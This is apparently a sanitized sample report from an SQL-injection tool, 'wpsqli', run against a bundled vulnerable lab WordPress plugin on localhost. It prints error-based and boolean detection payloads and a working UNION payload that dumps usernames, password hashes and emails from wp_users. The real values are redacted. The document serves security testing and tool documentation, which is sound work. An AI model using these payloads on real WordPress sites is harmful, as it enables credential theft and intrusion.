# wpsqli pwn — auto-generated report

> This is a **sanitized example** showing what `wpsqli pwn` produces against the bundled `lab/labvuln/` plugin. Live values (real password hash + email) are redacted.

- **Target:** `http://127.0.0.1:8080/wp-admin/admin-ajax.php?action=labvuln_lookup&id=1`
- **Param:** `id` (GET)
- **Started:** 2026-05-08T09:43:43
- **Finished:** 2026-05-08T09:44:16

## Phases

| # | Phase | OK | Duration | Summary | Artifact |
|---|---|---|---|---|---|
| 1 | scan | ✓ | 0.0s | skipped (--skip-recon) | — |
| 2 | enum | ✓ | 0.0s | skipped (--skip-recon) | — |
| 3 | detect | ✓ | 29.96s | 2 findings: ['boolean', 'error'] | `detect.json` |
| 4 | exploit | ✓ | 3.27s | union OK, keys=['column_count', 'context', 'reflected_column', 'mysql_version', 'mysql_user', 'current_db', 'wp_users_dump'] | `exploit_wp_users.json` |

## Detection findings (`detect.json`)

| Vector | Param | Technique | Payload | Evidence | Confidence |
|---|---|---|---|---|---|
| generic | `id` | error | `' AND extractvalue(1,concat(0x7e,(version())))-- -` | DB error string in response | 0.95 |
| generic | `id` | boolean | ` AND 1=1` (vs ` AND 1=2`) | `len(true)=167` vs `len(false)=105` | 0.85 |

## Exploit extraction (`exploit_wp_users.json`)

| Field | Value |
|---|---|
| `column_count` | 3 |
| `context` | `0` (integer, no quoting) |
| `reflected_column` | 0 (the `ID` field reflects in the JSON envelope) |
| `mysql_version` | `11.8.1-MariaDB-4` |
| `mysql_user` | `wpuser@localhost` |
| `current_db` | `wordpress` |

**Final UNION payload (URL-decoded):**

```sql
SELECT ID, post_title, post_status FROM wp_posts WHERE ID =
  0 UNION SELECT CONCAT_WS(0x7c,user_login,user_pass,user_email),NULL,NULL
    FROM wp_users LIMIT 5-- -
```

**Dumped row** (sanitized — real run extracted a live hash + email):

```text
admin | $wp$2y$12$EXAMPLE_HASH_REDACTED... | admin@example.com
```

## Notes

- Re-run with `--skip-recon` to bypass scan/enum on follow-up runs.
- Full extraction details live in `exploit_wp_users.json`.
- Per-finding evidence + payload strings live in `detect.json`.

---

*wpsqli — built by **Christ Jalabi**. MIT-licensed.*
